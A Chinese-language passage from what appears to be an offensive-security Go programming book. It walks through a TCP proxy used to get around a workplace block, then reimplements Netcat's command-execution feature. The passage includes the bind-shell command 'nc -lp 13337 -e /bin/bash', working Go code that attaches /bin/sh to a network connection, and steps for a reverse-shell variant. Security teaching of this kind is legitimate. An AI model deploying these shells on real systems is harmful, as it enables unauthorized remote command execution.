先来看乔的 `handle(net.Conn)` 函数。乔连接到 `joescatcam.website` ❶（回想一下，这个无法访问的主机不能从乔公司的工作站直接访问）。然后，乔两次使用 `Copy(Writer, Reader)`。第一次 ❸ 确保来自入站连接的数据被复制到与 `joescatcam.website` 的连接中。第二次 ❹ 确保从 `joescatcam.website` 读到的数据被写回到连接进来的客户端的连接中。由于 `Copy(Writer, Reader)` 是阻塞函数，会一直阻塞执行直到网络连接关闭，乔明智地把对 `Copy(Writer, Reader)` 的第一次调用封装在一个新的 goroutine ❷ 中。这确保 `handle(net.Conn)` 函数内的执行得以继续，从而可以进行第二次 `Copy(Writer, Reader)` 调用。

乔的代理监听 80 端口，并把从连接收到的任何流量，与 `joescatcam.website` 的 80 端口之间相互转发。乔，那个疯狂又浪费的家伙，用 curl 连接，确认了他可以通过 `joesproxy.com` 连到 `joescatcam.website`：

```bash
$ curl -i -X GET http://joesproxy.com
HTTP/1.1 200 OK
Date: Wed, 25 Nov 2020 19:51:54 GMT
Server: Apache/2.4.18 (Ubuntu)
Last-Modified: Thu, 27 Jun 2019 15:30:43 GMT
ETag: "6d-519594e7f2d25"
Accept-Ranges: bytes
Content-Length: 109
Vary: Accept-Encoding
Content-Type: text/html
--snip--
```

至此，乔成功了。他过上了梦想中的生活，一边看猫，一边浪费着 ACME 付薪水的工作时间和网络带宽。今天，有猫看了！

### 复制 Netcat 实现命令执行

在本节中，让我们复制 Netcat 一些更有意思的功能，特别是它那个巨大的安全漏洞。

Netcat 是 TCP/IP 的瑞士军刀，本质上是一个更灵活、可脚本化的 Telnet。它包含一项功能，允许把任意程序的 stdin 和 stdout 通过 TCP 重定向，这使攻击者能够，比如，把单个命令执行漏洞变成操作系统的 shell 访问。请看下面的命令：

```bash
$ nc -lp 13337 -e /bin/bash
```

这条命令在 13337 端口上创建一个监听服务器。任何连接进来的远程客户端，也许通过 Telnet，都能够执行任意的 bash 命令，这就是它被称为巨大的安全漏洞的原因。Netcat 允许你在编译程序时选择是否包含这项功能。（这是有充分理由的，你在标准 Linux 发行版中找到的大多数 Netcat 二进制文件都不包含这项功能。）它危险到我们要专门演示如何用 Go 来实现它！

首先，看一下 Go 的 `os/exec` 包。你将用它来运行操作系统命令。这个包定义了一个类型 `Cmd`，其中包含运行命令以及操纵 stdin 和 stdout 所需的方法和属性。你将把 stdin（一个 `Reader`）和 stdout（一个 `Writer`）重定向到 `Conn` 实例（它既是 `Reader` 又是 `Writer`）。

收到新连接时，可以使用 `os/exec` 中的 `Command(name string, arg ...string)` 函数创建一个新的 `Cmd` 实例。该函数的参数是操作系统命令和任意参数。在这个例子中，把 `/bin/sh` 硬编码为命令，并传入 `-i` 作为参数，让它处于交互模式，这样你就可以更可靠地操纵 stdin 和 stdout：

```go
cmd := exec.Command("/bin/sh", "-i")
```

这创建了一个 `Cmd` 实例，但还没有执行命令。操纵 stdin 和 stdout 有几种选择。你可以像前面讨论的那样使用 `Copy(Writer, Reader)`，或者直接把 `Reader` 和 `Writer` 赋值给 `Cmd`。我们采用后者，直接把 `Conn` 对象同时赋值给 `cmd.Stdin` 和 `cmd.Stdout`，如下所示：

```go
cmd.Stdin = conn
cmd.Stdout = conn
```

完成命令和流的设置后，使用 `cmd.Run()` 运行命令：

```go
if err := cmd.Run(); err != nil {
	// Handle error.
}
```

这套逻辑在 Linux 系统上运行得很好。但是，当你在 Windows 系统上调整并运行程序，用 `cmd.exe` 代替 `/bin/bash` 时，会发现连接的客户端始终收不到命令的输出，这是因为 Windows 对匿名管道有一些特殊的处理。这个问题有两种解决方案。

第一种，你可以调整代码，显式地强制刷新 stdout 来修正这个细微差别。不要直接把 `Conn` 赋值给 `cmd.Stdout`，而是实现一个封装了 `bufio.Writer`（带缓冲的 writer）的自定义 `Writer`，并显式调用其 `Flush` 方法来强制清空缓冲区。`bufio.Writer` 的示例用法请参阅本章前面的“[创建 Echo 服务器](#创建-echo-服务器)”。

下面是自定义 writer `Flusher` 的定义：

```go
// Flusher wraps bufio.Writer, explicitly flushing on all writes.
type Flusher struct {
	w *bufio.Writer
}

// NewFlusher creates a new Flusher from an io.Writer.
func NewFlusher(w io.Writer) *Flusher {
	return &Flusher{
		w: bufio.NewWriter(w),
	}
}

// Write writes bytes and explicitly flushes buffer.
❶ func (foo *Flusher) Write(b []byte) (int, error) {
	count, err := foo.w.Write(b)❷
	if err != nil {
		return -1, err
	}
	if err := foo.w.Flush()❸; err != nil {
		return -1, err
	}
	return count, err
}
```

`Flusher` 类型实现了 `Write([]byte)` 函数 ❶，它先把数据写入 ❷ 底层带缓冲的 writer，然后刷新 ❸ 输出。有了自定义 writer 的实现，就可以调整连接处理器，让它实例化并使用这个自定义的 `Flusher` 类型作为 `cmd.Stdout`：

```go
func handle(conn net.Conn) {
	// Explicitly calling /bin/sh and using -i for interactive mode
	// so that we can use it for stdin and stdout.
	// For Windows use exec.Command("cmd.exe").
	cmd := exec.Command("/bin/sh", "-i")

	// Set stdin to our connection
	cmd.Stdin = conn

	// Create a Flusher from the connection to use for stdout.
	// This ensures stdout is flushed adequately and sent via net.Conn.
	cmd.Stdout = NewFlusher(conn)

	// Run the command.
	if err := cmd.Run(); err != nil {
		log.Fatalln(err)
	}
}
```

这种方案虽然够用，但肯定不算优雅。尽管能工作的代码比优雅的代码更重要，我们还是借这个问题介绍 `io.Pipe()` 函数，它是 Go 的同步内存管道，可用于连接 `Reader` 和 `Writer`：

```go
func Pipe() (*PipeReader, *PipeWriter)
```

使用 `PipeReader` 和 `PipeWriter`，可以避免显式刷新 writer，并同步地连接 stdout 和 TCP 连接。你将再一次重写处理函数：

```go
func handle(conn net.Conn) {
	// Explicitly calling /bin/sh and using -i for interactive mode
	// so that we can use it for stdin and stdout.
	// For Windows use exec.Command("cmd.exe").
	cmd := exec.Command("/bin/sh", "-i")
	// Set stdin to our connection
	rp, wp := io.Pipe()❶
	cmd.Stdin = conn
	❷ cmd.Stdout = wp
	❸ go io.Copy(conn, rp)
	cmd.Run()
	conn.Close()
}
```

调用 `io.Pipe()` ❶ 会创建一对同步连接的 reader 和 writer：任何写入 writer（本例中的 `wp`）的数据，都会被 reader（`rp`）读取。因此，把 writer 赋值给 `cmd.Stdout` ❷，然后使用 `io.Copy(conn, rp)` ❸ 把 `PipeReader` 与 TCP 连接连起来。这里用 goroutine 来避免代码被阻塞。命令输出的任何标准输出都会被发送到 writer，随后经管道送到 reader，再通过 TCP 连接发出去。这样是不是优雅多了？

这样，你就从等待连接的 TCP 监听器的角度，成功实现了 Netcat 的巨大的安全漏洞。你可以用类似的逻辑，从连接客户端的角度实现这项功能，把本地二进制程序的 stdout 和 stdin 重定向到远程监听器。具体细节留给你自己确定，但很可能包括以下几步：

- 通过 `net.Dial(network, address string)` 与远程监听器建立连接。
- 通过 `exec.Command(name string, arg ...string)` 初始化一个 `Cmd`。
- 重定向 `Stdin` 和 `Stdout` 属性，使其使用 `net.Conn` 对象。
- 运行命令。

此时，监听器应该会收到一个连接。发送给客户端的任何数据都应被解释为客户端上的 stdin，而监听器收到的任何数据都应被解释为 stdout。这个示例的完整代码见 [https://github.com/blackhat-go/bhg/blob/master/ch-2/netcat-exec/main.go](https://github.com/blackhat-go/bhg/blob/master/ch-2/netcat-exec/main.go)。

## 总结

现在，你已经探索了 Go 在网络、I/O 和并发方面的实际应用，接下来我们去创建可用的 HTTP 客户端。
